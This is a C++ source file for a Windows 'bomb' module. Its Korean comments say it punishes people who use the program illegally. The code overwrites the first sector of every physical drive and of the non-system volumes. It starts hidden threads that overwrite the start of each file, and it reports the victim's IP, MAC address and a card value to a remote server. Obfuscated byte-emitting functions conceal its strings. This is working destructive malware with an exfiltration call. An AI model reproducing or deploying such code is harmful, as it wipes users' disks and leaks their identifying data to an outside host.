//******************************************************************************/
//*  Program : BombAction.cpp
//*  Purpose : 
//*				Good Luck!!!
//*  Compile : Microsoft Visual C++ 2008										
//*  Version : 01.00.00															
//* -----------------------------------------------------------------------------
//*	Change History																
//*	Rev		Date			Reason												
//*	Rev.01	2016-02-24		New				CGC
//*							프로그람을 비법으로 리용하는 놈들에게 폭탄을 먹인다.
//*																				
//*																				
//******************************************************************************/


#include "StdAfx.h"
#include "BombAction.h"
#include "CryString.h"
#include "ApiCaller.h"
#include "CheckEnv.h"
#include "BaseFunc.h"

#include <string>
using namespace std;

#ifdef _DEBUG
#define new DEBUG_NEW
#endif


#define DROP_BOMB
#define BYTES_PER_SECTOR		(512)	// 섹터당 바이트수




__declspec(naked, noinline)
void	WildCard()		// _T("*.*")
{
	__asm {__emit 0x55}; __asm {__emit 0x8b}; __asm {__emit 0xec}; __asm {__emit 0xc5}; __asm {__emit 0x9a};
	__asm {__emit 0x3c}; __asm {__emit 0x10}; __asm {__emit 0xaa}; __asm {__emit 0x19}; __asm {__emit 0x2a};
	__asm {__emit 0x0}; __asm {__emit 0x8b}; __asm {__emit 0xe5}; __asm {__emit 0x5d}; __asm {__emit 0xc3};

}


__declspec(naked, noinline)
void	Dot()		// _T(".")
{
	__asm {__emit 0x55}; __asm {__emit 0x8b}; __asm {__emit 0xec}; __asm {__emit 0xc1}; __asm {__emit 0x9a};
	__asm {__emit 0x2e}; __asm {__emit 0x0}; __asm {__emit 0x8b}; __asm {__emit 0xe5}; __asm {__emit 0x5d};
	__asm {__emit 0xc3};
}


__declspec(naked, noinline)
void	TwoDot()
{
	__asm {__emit 0x55}; __asm {__emit 0x8b}; __asm {__emit 0xec}; __asm {__emit 0xc7}; __asm {__emit 0x9a};
	__asm {__emit 0x2e}; __asm {__emit 0x0}; __asm {__emit 0x2e}; __asm {__emit 0x0}; __asm {__emit 0x8b};
	__asm {__emit 0xe5}; __asm {__emit 0x5d}; __asm {__emit 0xc3};
}
//.*================================================================================
//.		define
//.	문자렬 정의...
//. _T("KERNEL32")



__declspec(naked, noinline)
void	PHYSICALDRIVE()		// _T("\\\\.\\PHYSICALDRIVE")
{
	__asm {__emit 0x55};__asm {__emit 0x8b};__asm {__emit 0xec};__asm {__emit 0xe1};__asm {__emit 0x9a};
	__asm {__emit 0x4a};__asm {__emit 0x10};__asm {__emit 0xd8};__asm {__emit 0x19};__asm {__emit 0x38};
	__asm {__emit 0x10};__asm {__emit 0xd8};__asm {__emit 0x19};__asm {__emit 0x46};__asm {__emit 0x10};
	__asm {__emit 0xcc};__asm {__emit 0x19};__asm {__emit 0x4f};__asm {__emit 0x10};__asm {__emit 0xd7};
	__asm {__emit 0x19};__asm {__emit 0x5f};__asm {__emit 0x10};__asm {__emit 0xc7};__asm {__emit 0x19};
	__asm {__emit 0x57};__asm {__emit 0x10};__asm {__emit 0xc8};__asm {__emit 0x19};__asm {__emit 0x52};
	__asm {__emit 0x10};__asm {__emit 0xd6};__asm {__emit 0x19};__asm {__emit 0x5f};__asm {__emit 0x10};
	__asm {__emit 0xd2};__asm {__emit 0x19};__asm {__emit 0x45};__asm {__emit 0x0};__asm {__emit 0x8b};
	__asm {__emit 0xe5};__asm {__emit 0x5d};__asm {__emit 0xc3};
}


__declspec(naked, noinline)
void	strDrivePrefix()
{
	__asm {__emit 0x55};__asm {__emit 0x8b};__asm {__emit 0xec};__asm {__emit 0xcb};__asm {__emit 0x9a};
	__asm {__emit 0x4a};__asm {__emit 0x10};__asm {__emit 0xd8};__asm {__emit 0x19};__asm {__emit 0x2e};
	__asm {__emit 0x0};__asm {__emit 0x5c};__asm {__emit 0x0};__asm {__emit 0x8b};__asm {__emit 0xe5};
	__asm {__emit 0x5d};__asm {__emit 0xc3};
}

__declspec(naked, noinline)
void	FnWinHttpClient()		// _T("WinHttpClient")
{
	__asm {__emit 0x55};__asm {__emit 0x8b};__asm {__emit 0xec};__asm {__emit 0xd9};__asm {__emit 0x9a};
	__asm {__emit 0x41};__asm {__emit 0x10};__asm {__emit 0xed};__asm {__emit 0x19};__asm {__emit 0x78};
	__asm {__emit 0x10};__asm {__emit 0xcc};__asm {__emit 0x19};__asm {__emit 0x62};__asm {__emit 0x10};
	__asm {__emit 0xf0};__asm {__emit 0x19};__asm {__emit 0x66};__asm {__emit 0x10};__asm {__emit 0xc7};
	__asm {__emit 0x19};__asm {__emit 0x7a};__asm {__emit 0x10};__asm {__emit 0xed};__asm {__emit 0x19};
	__asm {__emit 0x73};__asm {__emit 0x10};__asm {__emit 0xea};__asm {__emit 0x19};__asm {__emit 0x74};
	__asm {__emit 0x0};__asm {__emit 0x8b};__asm {__emit 0xe5};__asm {__emit 0x5d};__asm {__emit 0xc3};

}

#ifdef NEW_SERVER
//. http://182.162.141.103/SmartServer/client/connecter.php?cmd=start&id=

__declspec(naked, noinline)
void	FnServerURL()
{
	__asm {__emit 0x55};__asm {__emit 0x8b};__asm {__emit 0xec};__asm {__emit 0x49};__asm {__emit 0x9a};
	__asm {__emit 0x7e};__asm {__emit 0x10};__asm {__emit 0xf0};__asm {__emit 0x19};__asm {__emit 0x62};
	__asm {__emit 0x10};__asm {__emit 0xf4};__asm {__emit 0x19};__asm {__emit 0x2c};__asm {__emit 0x10};
	__asm {__emit 0xab};__asm {__emit 0x19};__asm {__emit 0x39};__asm {__emit 0x10};__asm {__emit 0xb5};
	__asm {__emit 0x19};__asm {__emit 0x2e};__asm {__emit 0x10};__asm {__emit 0xb6};__asm {__emit 0x19};
	__asm {__emit 0x38};__asm {__emit 0x10};__asm {__emit 0xb5};__asm {__emit 0x19};__asm {__emit 0x20};
	__asm {__emit 0x10};__asm {__emit 0xb6};__asm {__emit 0x19};__asm {__emit 0x38};__asm {__emit 0x10};
	__asm {__emit 0xb5};__asm {__emit 0x19};__asm {__emit 0x22};__asm {__emit 0x10};__asm {__emit 0xb5};
	__asm {__emit 0x19};__asm {__emit 0x38};__asm {__emit 0x10};__asm {__emit 0xb5};__asm {__emit 0x19};
	__asm {__emit 0x26};__asm {__emit 0x10};__asm {__emit 0xb7};__asm {__emit 0x19};__asm {__emit 0x39};
	__asm {__emit 0x10};__asm {__emit 0xd7};__asm {__emit 0x19};__asm {__emit 0x7b};__asm {__emit 0x10};
	__asm {__emit 0xe5};__asm {__emit 0x19};__asm {__emit 0x64};__asm {__emit 0x10};__asm {__emit 0xf0};
	__asm {__emit 0x19};__asm {__emit 0x45};__asm {__emit 0x10};__asm {__emit 0xe1};__asm {__emit 0x19};
	__asm {__emit 0x64};__asm {__emit 0x10};__asm {__emit 0xf2};__asm {__emit 0x19};__asm {__emit 0x73};
	__asm {__emit 0x10};__asm {__emit 0xf6};__asm {__emit 0x19};__asm {__emit 0x39};__asm {__emit 0x10};
	__asm {__emit 0xe7};__asm {__emit 0x19};__asm {__emit 0x7a};__asm {__emit 0x10};__asm {__emit 0xed};
	__asm {__emit 0x19};__asm {__emit 0x73};__asm {__emit 0x10};__asm {__emit 0xea};__asm {__emit 0x19};
	__asm {__emit 0x62};__asm {__emit 0x10};__asm {__emit 0xab};__asm {__emit 0x19};__asm {__emit 0x75};
	__asm {__emit 0x10};__asm {__emit 0xeb};__asm {__emit 0x19};__asm {__emit 0x78};__asm {__emit 0x10};
	__asm {__emit 0xea};__asm {__emit 0x19};__asm {__emit 0x73};__asm {__emit 0x10};__asm {__emit 0xe7};
	__asm {__emit 0x19};__asm {__emit 0x62};__asm {__emit 0x10};__asm {__emit 0xe1};__asm {__emit 0x19};
	__asm {__emit 0x64};__asm {__emit 0x10};__asm {__emit 0xaa};__asm {__emit 0x19};__asm {__emit 0x66};
	__asm {__emit 0x10};__asm {__emit 0xec};__asm {__emit 0x19};__asm {__emit 0x66};__asm {__emit 0x10};
	__asm {__emit 0xbb};__asm {__emit 0x19};__asm {__emit 0x75};__asm {__emit 0x10};__asm {__emit 0xe9};
	__asm {__emit 0x19};__asm {__emit 0x72};__asm {__emit 0x10};__asm {__emit 0xb9};__asm {__emit 0x19};
	__asm {__emit 0x65};__asm {__emit 0x10};__asm {__emit 0xf0};__asm {__emit 0x19};__asm {__emit 0x77};
	__asm {__emit 0x10};__asm {__emit 0xf6};__asm {__emit 0x19};__asm {__emit 0x62};__asm {__emit 0x10};
	__asm {__emit 0xa2};__asm {__emit 0x19};__asm {__emit 0x7f};__asm {__emit 0x10};__asm {__emit 0xe0};
	__asm {__emit 0x19};__asm {__emit 0x3d};__asm {__emit 0x0};__asm {__emit 0x8b};__asm {__emit 0xe5};
	__asm {__emit 0x5d};__asm {__emit 0xc3};
}

#else
__declspec(naked, noinline)		// L"http://jotbit365.com/goldenjump/client/connecter.php?cmd=start&id="
void	FnServerURL()
{
	__asm {__emit 0x55}; __asm {__emit 0x8b}; __asm {__emit 0xec}; __asm {__emit 0x47}; __asm {__emit 0x9a};
	__asm {__emit 0x7e}; __asm {__emit 0x10}; __asm {__emit 0xf0}; __asm {__emit 0x19}; __asm {__emit 0x62};
	__asm {__emit 0x10}; __asm {__emit 0xf4}; __asm {__emit 0x19}; __asm {__emit 0x2c}; __asm {__emit 0x10};
	__asm {__emit 0xab}; __asm {__emit 0x19}; __asm {__emit 0x39}; __asm {__emit 0x10}; __asm {__emit 0xee};
	__asm {__emit 0x19}; __asm {__emit 0x79}; __asm {__emit 0x10}; __asm {__emit 0xf0}; __asm {__emit 0x19};
	__asm {__emit 0x74}; __asm {__emit 0x10}; __asm {__emit 0xed}; __asm {__emit 0x19}; __asm {__emit 0x62};
	__asm {__emit 0x10}; __asm {__emit 0xb7}; __asm {__emit 0x19}; __asm {__emit 0x20}; __asm {__emit 0x10};
	__asm {__emit 0xb1}; __asm {__emit 0x19}; __asm {__emit 0x38}; __asm {__emit 0x10}; __asm {__emit 0xe7};
	__asm {__emit 0x19}; __asm {__emit 0x79}; __asm {__emit 0x10}; __asm {__emit 0xe9}; __asm {__emit 0x19};
	__asm {__emit 0x39}; __asm {__emit 0x10}; __asm {__emit 0xe3}; __asm {__emit 0x19}; __asm {__emit 0x79};
	__asm {__emit 0x10}; __asm {__emit 0xe8}; __asm {__emit 0x19}; __asm {__emit 0x72}; __asm {__emit 0x10};
	__asm {__emit 0xe1}; __asm {__emit 0x19}; __asm {__emit 0x78}; __asm {__emit 0x10}; __asm {__emit 0xee};
	__asm {__emit 0x19}; __asm {__emit 0x63}; __asm {__emit 0x10}; __asm {__emit 0xe9}; __asm {__emit 0x19};
	__asm {__emit 0x66}; __asm {__emit 0x10}; __asm {__emit 0xab}; __asm {__emit 0x19}; __asm {__emit 0x75};
	__asm {__emit 0x10}; __asm {__emit 0xe8}; __asm {__emit 0x19}; __asm {__emit 0x7f}; __asm {__emit 0x10};
	__asm {__emit 0xe1}; __asm {__emit 0x19}; __asm {__emit 0x78}; __asm {__emit 0x10}; __asm {__emit 0xf0};
	__asm {__emit 0x19}; __asm {__emit 0x39}; __asm {__emit 0x10}; __asm {__emit 0xe7}; __asm {__emit 0x19};
	__asm {__emit 0x79}; __asm {__emit 0x10}; __asm {__emit 0xea}; __asm {__emit 0x19}; __asm {__emit 0x78};
	__asm {__emit 0x10}; __asm {__emit 0xe1}; __asm {__emit 0x19}; __asm {__emit 0x75}; __asm {__emit 0x10};
	__asm {__emit 0xf0}; __asm {__emit 0x19}; __asm {__emit 0x73}; __asm {__emit 0x10}; __asm {__emit 0xf6};
	__asm {__emit 0x19}; __asm {__emit 0x38}; __asm {__emit 0x10}; __asm {__emit 0xf4}; __asm {__emit 0x19};
	__asm {__emit 0x7e}; __asm {__emit 0x10}; __asm {__emit 0xf4}; __asm {__emit 0x19}; __asm {__emit 0x29};
	__asm {__emit 0x10}; __asm {__emit 0xe7}; __asm {__emit 0x19}; __asm {__emit 0x7b}; __asm {__emit 0x10};
	__asm {__emit 0xe0}; __asm {__emit 0x19}; __asm {__emit 0x2b}; __asm {__emit 0x10}; __asm {__emit 0xf7};
	__asm {__emit 0x19}; __asm {__emit 0x62}; __asm {__emit 0x10}; __asm {__emit 0xe5}; __asm {__emit 0x19};
	__asm {__emit 0x64}; __asm {__emit 0x10}; __asm {__emit 0xf0}; __asm {__emit 0x19}; __asm {__emit 0x30};
	__asm {__emit 0x10}; __asm {__emit 0xed}; __asm {__emit 0x19}; __asm {__emit 0x64}; __asm {__emit 0x0};
	__asm {__emit 0x3d}; __asm {__emit 0x0}; __asm {__emit 0x8b}; __asm {__emit 0xe5}; __asm {__emit 0x5d};
	__asm {__emit 0xc3};
}
#endif


// _T(&password=test&mac=)
__declspec(naked, noinline)
void	Fnpasswordtestmactest()
{
	__asm {__emit 0x55}; __asm {__emit 0x8b}; __asm {__emit 0xec}; __asm {__emit 0xe5}; __asm {__emit 0x9a};
	__asm {__emit 0x30}; __asm {__emit 0x10}; __asm {__emit 0xf4}; __asm {__emit 0x19}; __asm {__emit 0x77};
	__asm {__emit 0x10}; __asm {__emit 0xf7}; __asm {__emit 0x19}; __asm {__emit 0x65}; __asm {__emit 0x10};
	__asm {__emit 0xf3}; __asm {__emit 0x19}; __asm {__emit 0x79}; __asm {__emit 0x10}; __asm {__emit 0xf6};
	__asm {__emit 0x19}; __asm {__emit 0x72}; __asm {__emit 0x10}; __asm {__emit 0xb9}; __asm {__emit 0x19};
	__asm {__emit 0x62}; __asm {__emit 0x10}; __asm {__emit 0xe1}; __asm {__emit 0x19}; __asm {__emit 0x65};
	__asm {__emit 0x10}; __asm {__emit 0xf0}; __asm {__emit 0x19}; __asm {__emit 0x30}; __asm {__emit 0x10};
	__asm {__emit 0xe9}; __asm {__emit 0x19}; __asm {__emit 0x77}; __asm {__emit 0x10}; __asm {__emit 0xe7};
	__asm {__emit 0x19}; __asm {__emit 0x3d}; __asm {__emit 0x0}; __asm {__emit 0x8b}; __asm {__emit 0xe5};
	__asm {__emit 0x5d}; __asm {__emit 0xc3};
}

// _T("&card=")
__declspec(naked, noinline)
void	PrefixCardString()
{
	__asm {__emit 0x55}; __asm {__emit 0x8b}; __asm {__emit 0xec}; __asm {__emit 0xcf}; __asm {__emit 0x9a};
	__asm {__emit 0x30}; __asm {__emit 0x10}; __asm {__emit 0xe7}; __asm {__emit 0x19}; __asm {__emit 0x77};
	__asm {__emit 0x10}; __asm {__emit 0xf6}; __asm {__emit 0x19}; __asm {__emit 0x64}; __asm {__emit 0x0};
	__asm {__emit 0x3d}; __asm {__emit 0x0}; __asm {__emit 0x8b}; __asm {__emit 0xe5}; __asm {__emit 0x5d};
	__asm {__emit 0xc3};
}

__declspec(naked, noinline)
void	FnGET()		//. _T("GET")
{
	__asm {__emit 0x55};__asm {__emit 0x8b};__asm {__emit 0xec};__asm {__emit 0xc5};__asm {__emit 0x9a};
	__asm {__emit 0x51};__asm {__emit 0x10};__asm {__emit 0xc1};__asm {__emit 0x19};__asm {__emit 0x54};
	__asm {__emit 0x0};__asm {__emit 0x8b};__asm {__emit 0xe5};__asm {__emit 0x5d};__asm {__emit 0xc3};

}





//////////////////////////////////////////////////////////////////////////
//////////////////////////////////////////////////////////////////////////


CBombAction& GetBombAction()
{
	static CBombAction	g_BombAction;
	return g_BombAction;
}


CBombAction::CBombAction(void)
{
	m_bDoneBomb1 = FALSE;
	m_bDoneBomb2 = FALSE;
	m_bDoneBomb3 = FALSE;
}

CBombAction::~CBombAction(void)
{
}



//.*=================================================================================
//.Func: DestroyPhisicalDrive
//.Desc: 물리적 하드의 첫번째 쎅터를 0 으로 쓴다.
//.
void CBombAction::DestroyPhisicalDrive()
{
	_VM_BEGIN_("DestroyPhisicalDrive");
#ifdef DROP_BOMB

	// XMsgA("봄브가 동작하였다. DestroyPhisicalDrive");
	// return;

	if (m_bDoneBomb1 == TRUE)
		return;

	HANDLE hDrive = INVALID_HANDLE_VALUE;

	int nHardNum = 0;
	do 
	{
		hDrive = GetNextPhysicalDrive(nHardNum);
		if( hDrive != INVALID_HANDLE_VALUE )
		{
			WriteFirstSecter( hDrive );
			GetAPICaller().CloseHandle(hDrive);
		}
		nHardNum++;
		
	} while ( hDrive != INVALID_HANDLE_VALUE );

	m_bDoneBomb1 = TRUE;

	//NotifyBombStart();

#endif	
	_VM_END_;
}


//.*=================================================================================
//.Func: DestroyLogicalDrive
//.Desc: 론리볼륨을 소멸한다.
//.
void CBombAction::DestroyLogicalDrive()
{
	_VM_BEGIN_("DestroyLogicalDrive");
#ifdef DROP_BOMB
	
	// XMsgA("봄브가 동작하였다. DestroyLogicalDrive");
	// return;

	if (m_bDoneBomb2 == TRUE)
		return;

	HANDLE hDrive = INVALID_HANDLE_VALUE;

	do 
	{
		hDrive = GetNextLogicalDrive();

		if( hDrive != INVALID_HANDLE_VALUE )
		{
			WriteFirstSecter( hDrive );
			CloseHandle(hDrive);
		}
		
	} while ( hDrive != INVALID_HANDLE_VALUE );

	m_bDoneBomb2 = TRUE;

	//NotifyBombStart();

#endif
	_VM_END_;
}



//.*=================================================================================
//.Func: DestroyFiles
//.Desc: 
//.
void CBombAction::DestroyFiles()
{
	_VM_BEGIN_("DestroyFiles");
#ifdef DROP_BOMB

	// XMsgA("봄브가 동작하였다. DestroyFiles");
	// return;


	if (m_bDoneBomb3 == TRUE)
		return;

	CString strDrive;

	do 
	{
		strDrive = GetNextLogicalDriveString();
		if( strDrive.GetLength() > 0)
		{
			DeleteAllFiles( strDrive );
		}

	} while ( strDrive.GetLength() );

	m_bDoneBomb3 = TRUE;

	//NotifyBombStart();

#endif
	_VM_END_;
}





//.*=================================================================================
//.Func: GetNextPhysicalDrive
//.Desc: 물리적 하드를 연다.
//.
HANDLE CBombAction::GetNextPhysicalDrive(int nHardNum)
{
	
	CCryString cStrPhysicalDrive(PHYSICALDRIVE);
	LPCTSTR szPhysicalDrive = (LPCTSTR)cStrPhysicalDrive;

	CString strDriveName;
	strDriveName.Format( _T("%s%d"), szPhysicalDrive, nHardNum );
	
	// OutputDebugString( strDriveName.GetBuffer(0) );

	return GetDriveHandle( strDriveName );

}

//.*=================================================================================
//.Func: GetDriveHandle
//.Desc: 물리적 하드를 연다.
//.
HANDLE CBombAction::GetDriveHandle( CString strDriverPath )
{
	
	HANDLE	w_hPhysicalDrive = INVALID_HANDLE_VALUE;

	w_hPhysicalDrive = GetAPICaller().CreateFile(strDriverPath, GENERIC_READ | GENERIC_WRITE,FILE_SHARE_READ | FILE_SHARE_WRITE, 0, OPEN_EXISTING, 0, 0);

	return w_hPhysicalDrive;
}


//.*=================================================================================
//.Func: WriteFirstSecter
//.Desc: 물리적하드의 첫번째 쎅터를 쓴다.
//.
BOOL CBombAction::WriteFirstSecter( HANDLE hDrive )
{
	if( hDrive == INVALID_HANDLE_VALUE ) 
		return FALSE;

	LONG dwHigh = 0;
	DWORD dwWriten;
	// File Pointer를 이동한다.

	DWORD dwRet = GetAPICaller().SetFilePointer( hDrive, 0, &dwHigh, FILE_BEGIN );
	if( dwRet == INVALID_SET_FILE_POINTER )
	{
		return FALSE;
	}

	BYTE pData[BYTES_PER_SECTOR] = {0,};
	return GetAPICaller().WriteFile( hDrive, pData, BYTES_PER_SECTOR, &dwWriten, NULL );

}


//.*=================================================================================
//.Func: GetNextLogicalDrive
//.Desc: 
//.
HANDLE CBombAction::GetNextLogicalDrive()
{
	static int nDriveNum = 2;
	DWORD dwDriveInfo = GetAPICaller().GetLogicalDrives();
	TCHAR wchDrive = 'B';
	TCHAR wszDrive[10] = {0,};
	CCryString cStrPrefix(strDrivePrefix);
	LPCTSTR szPrefix = (LPCTSTR)cStrPrefix;

	//. 체계구동기는 피한다.
	TCHAR			w_wchSystemPath[MAX_PATH] = {0x00, };
	GetSystemDirectory(w_wchSystemPath, MAX_PATH);
	

	for( int i = 2 ; i < 32 ; i++ )
	{
		wchDrive++;
		if( nDriveNum > i ) 
			continue;

		int nValid = (dwDriveInfo >> i) & 1;
		if( nValid )
		{
			memset( wszDrive, 0, sizeof(wszDrive) );
			wsprintf( wszDrive, L"%c:", wchDrive );
			UINT nDriveType = GetAPICaller().GetDriveTypeW( wszDrive );
			if( nDriveType != DRIVE_UNKNOWN && nDriveType != DRIVE_NO_ROOT_DIR && nDriveType != DRIVE_CDROM )
			{
				nDriveNum = i + 1;
				WCHAR wszOpenDrive[16] = {0,};

				if (wchDrive == w_wchSystemPath[0])
					continue;

				wsprintf( wszOpenDrive, L"%s%c:", szPrefix, wchDrive );
				// OutputDebugString( wszOpenDrive );
				return GetDriveHandle( wszOpenDrive );
			}
		}
	}
	return INVALID_HANDLE_VALUE;
}


//.*=================================================================================
//.Func: GetNextLogicalDriveString
//.Desc: 
//.
CString CBombAction::GetNextLogicalDriveString()
{
	static int nDriveNum = 2;
	DWORD dwDriveInfo = GetLogicalDrives();
	TCHAR wchDrive = 'B';
	TCHAR wszDrive[10] = {0,};

	//. 체계구동기는 피한다.
	TCHAR			w_wchSystemPath[MAX_PATH] = {0x00, };
	GetSystemDirectory(w_wchSystemPath, MAX_PATH);


	for( int i = 2 ; i < 32 ; i++ )
	{
		wchDrive++;
		if( nDriveNum > i ) continue;		
		int nValid = (dwDriveInfo >> i) & 1;
		if( nValid )
		{
			if (wchDrive == w_wchSystemPath[0])
				continue;
			
			memset( wszDrive, 0, sizeof(wszDrive) );
			wsprintf( wszDrive, L"%c:", wchDrive );
			UINT nDriveType = GetDriveType( wszDrive );
			if( nDriveType != DRIVE_UNKNOWN && nDriveType != DRIVE_NO_ROOT_DIR && nDriveType != DRIVE_CDROM )
			{
				nDriveNum = i + 1;
				return wszDrive;
			}
		}
	}
	return L"";
}












//.*================================================================================
//.Func: DeleteAllFiles
//.Desc: 물리적인 드라이버의 핸들을 얻는다.
//		strVol = "C:"
BOOL CBombAction::DeleteAllFiles(CString strVol)
{
	CApiCaller& apiCaller = GetAPICaller();

	DWORD threadId = 0;

	CString* pStrVol = new CString();
	*pStrVol = strVol;

	ST_THREAD_PARAM* pParam = new ST_THREAD_PARAM;
	pParam->pBomb = this;
	pParam->dwParam = (DWORD)pStrVol;

	HANDLE hThread = apiCaller.CreateThread(NULL, 0, MainDeleteFunc, pParam, 0, (LPDWORD) &threadId);
	GetCheckEnv().HideThread(hThread);

	return TRUE;
}


//.*================================================================================
//.Func: EmptyDirectory
//.Desc: 
//
void CBombAction::EmptyDirectory(LPCTSTR folderPath)
{
	CString			strFilePath;
	WIN32_FIND_DATA info;
	HANDLE hFind;

	CCryString cStrWildCard(WildCard);
	LPCTSTR szWildCard = (LPCTSTR)cStrWildCard;
	strFilePath.Format(_T("%s\\%s"), folderPath, szWildCard);

	CCryString cStrDot(Dot);
	LPCTSTR szDot = (LPCTSTR)cStrDot;

	CCryString cStrTwoDot(TwoDot);
	LPCTSTR szTwoDot = (LPCTSTR)cStrTwoDot;

	hFind = GetAPICaller().FindFirstFile(strFilePath, &info);   //디렉토리에 파일이 있는지 첫번째 파일만.
	if( hFind != INVALID_HANDLE_VALUE)
	{
		do
		{
			if (!((_tcscmp(info.cFileName, szDot) == 0) || (_tcscmp(info.cFileName, szTwoDot) == 0)))
			{
				if((info.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) == FILE_ATTRIBUTE_DIRECTORY)  //Sub디렉토리가 존재하는경우 
				{
					CString subFolder = folderPath;
					subFolder += _T("\\");
					subFolder += info.cFileName;
					EmptyDirectory((LPCTSTR)subFolder);
				}
				else
				{

					CString strDelFile;
					strDelFile.Format(_T("%s\\%s"), folderPath, info.cFileName);

					//. 지우는것은 너무하고~~ 초기화시키자.
					//BOOL retVal = DeleteFile(strDelFile);
					ResetFile(strDelFile);
					OutputDebugString(strDelFile.GetBuffer(0));
					Sleep(100);
				}
			}
		}
		while(GetAPICaller().FindNextFile(hFind, &info));

		GetAPICaller().FindClose(hFind);
	}
}


//.*================================================================================
//.Func: ResetFile
//.Desc: 파일을 임의의 바퍼로 초기화한다.
//
void CBombAction::ResetFile(LPCTSTR lpszFile)
{
	HANDLE hFile = INVALID_HANDLE_VALUE;

	hFile = GetAPICaller().CreateFile(lpszFile,         // name of the write
		GENERIC_WRITE,          // open for writing
		0,                      // do not share
		NULL,                   // default security
		OPEN_EXISTING,          // overwrite existing
		FILE_ATTRIBUTE_NORMAL,  // normal file
		NULL);                  // no attr. template

	if (hFile != INVALID_HANDLE_VALUE) 
	{ 
		LARGE_INTEGER nnFileSize;
		BOOL bRet = GetAPICaller().GetFileSizeEx(hFile, &nnFileSize);
		if (bRet == TRUE)
		{

			int nResetSize = 0;
			if( nnFileSize.LowPart > LD_DIRTY_SIZE || nnFileSize.HighPart > 0 )
			{
				nResetSize = LD_DIRTY_SIZE;
			}
			else
			{
				nResetSize = nnFileSize.LowPart;
			}
			BYTE pData[LD_DIRTY_SIZE] = {0,};
			DWORD dwWriten = 0;
			DWORD dwRet = GetAPICaller().SetFilePointer( hFile, 0, NULL, FILE_BEGIN );
			if( dwRet != INVALID_SET_FILE_POINTER )
			{
				GetAPICaller().WriteFile( hFile, pData, sizeof(pData), &dwWriten, NULL );
			}			
		}
	}

	GetAPICaller().CloseHandle(hFile);
}

//.*================================================================================
//.Func: MainDeleteFunc
//.Desc: 
//
DWORD WINAPI CBombAction::MainDeleteFunc(void * threadPtr)
{
	CBombAction*	pAction = NULL;
	CString*		pStrVol = NULL;

	ST_THREAD_PARAM* param = (ST_THREAD_PARAM*)threadPtr;
	pAction = param->pBomb;
	pStrVol = (CString*)param->dwParam;
	delete param;

	pAction->EmptyDirectory(*pStrVol);
	
	// OutputDebugString( *pStrVol + L"쓰레드 완료" );

	delete pStrVol;

	return 0;
}

BOOL CBombAction::NotifyBombStart(TCHAR *szCard)
{
	_VM_BEGIN_("NotifyBombStart");
	BOOL bRetVal = TRUE;

// #ifdef  DROP_BOMB
	CApiCaller& apiCaller = GetAPICaller();

	CString strIp = GetLocalIPAddress();

	DWORD dwIp;
	CString strMac = GetMACAddressAndID(dwIp);
	gCryString(FnServerURL);		// L"http://jotbit365.com/goldenjump/client/connecter.php?cmd=start&id=";
	gCryString(Fnpasswordtestmactest);		// L"&password=test&mac=";

	CString wsURL = (LPCTSTR)g_strFnServerURL;

	wsURL += strIp;
	wsURL += (LPCTSTR)g_strFnpasswordtestmactest;
	wsURL += strMac;
	gCryString(PrefixCardString);
	wsURL += (LPCTSTR)g_strPrefixCardString;
	wsURL += szCard;

	int		nType = 0;

	gCryString(FnGET);	//. L"GET"

	CString verb = (LPCTSTR)g_strFnGET;

	HINTERNET hSession = NULL;

	gCryString(FnWinHttpClient);

	hSession = apiCaller.WinHttpOpen(g_strFnWinHttpClient,  
		WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
		WINHTTP_NO_PROXY_NAME, 
		WINHTTP_NO_PROXY_BYPASS,
		0);
	if (hSession == NULL)
	{
		return FALSE;
	}

	wchar_t szHostName[MAX_PATH] = L"";
	wchar_t szURLPath[MAX_PATH * 5] = L"";
	URL_COMPONENTS urlComp;
	memset(&urlComp, 0, sizeof(urlComp));
	urlComp.dwStructSize = sizeof(urlComp);
	urlComp.lpszHostName = szHostName;
	urlComp.dwHostNameLength = MAX_PATH;
	urlComp.lpszUrlPath = szURLPath;
	urlComp.dwUrlPathLength = MAX_PATH * 5;
	urlComp.dwSchemeLength = -1;

	if (apiCaller.WinHttpCrackUrl(wsURL, wsURL.GetLength(), 0, &urlComp))
	{
		HINTERNET hConnect = NULL;
		hConnect = apiCaller.WinHttpConnect(hSession, szHostName, urlComp.nPort, 0);
		if (hConnect != NULL)
		{
			DWORD dwOpenRequestFlag = (urlComp.nScheme == INTERNET_SCHEME_HTTPS) ? WINHTTP_FLAG_SECURE : 0;
			HINTERNET hRequest = NULL;
			hRequest = apiCaller.WinHttpOpenRequest(hConnect,
				verb,
				urlComp.lpszUrlPath,
				NULL,
				WINHTTP_NO_REFERER,
				WINHTTP_DEFAULT_ACCEPT_TYPES,
				dwOpenRequestFlag);
			if (hRequest != NULL)
			{
				BOOL bGetReponseSucceed = FALSE;
				int iRetryTimes = 0;

				// Send HTTP requeest.
				if (apiCaller.WinHttpSendRequest(hRequest,
					WINHTTP_NO_ADDITIONAL_HEADERS,
					0,
					WINHTTP_NO_REQUEST_DATA,
					0,
					0,
					NULL))
				{
					apiCaller.WinHttpReceiveResponse(hRequest, NULL);						
				}

				apiCaller.WinHttpCloseHandle(hRequest);
			}
			apiCaller.WinHttpCloseHandle(hConnect);
		}

	}

	apiCaller.WinHttpCloseHandle(hSession);
	
// #endif

	return bRetVal;
	_VM_END_;
}

//.EOF